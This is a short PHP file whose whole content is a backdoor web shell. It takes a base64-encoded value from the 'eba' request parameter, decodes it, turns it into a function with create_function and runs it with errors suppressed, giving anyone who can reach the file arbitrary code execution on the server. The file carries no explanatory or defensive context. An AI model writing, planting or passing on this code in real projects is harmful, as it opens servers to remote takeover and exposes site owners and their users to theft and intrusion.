<?php
if(!empty($_REQUEST['eba'])){$eba=base64_decode($_REQUEST['eba']);$eba=create_function('',$eba);@$eba();exit;}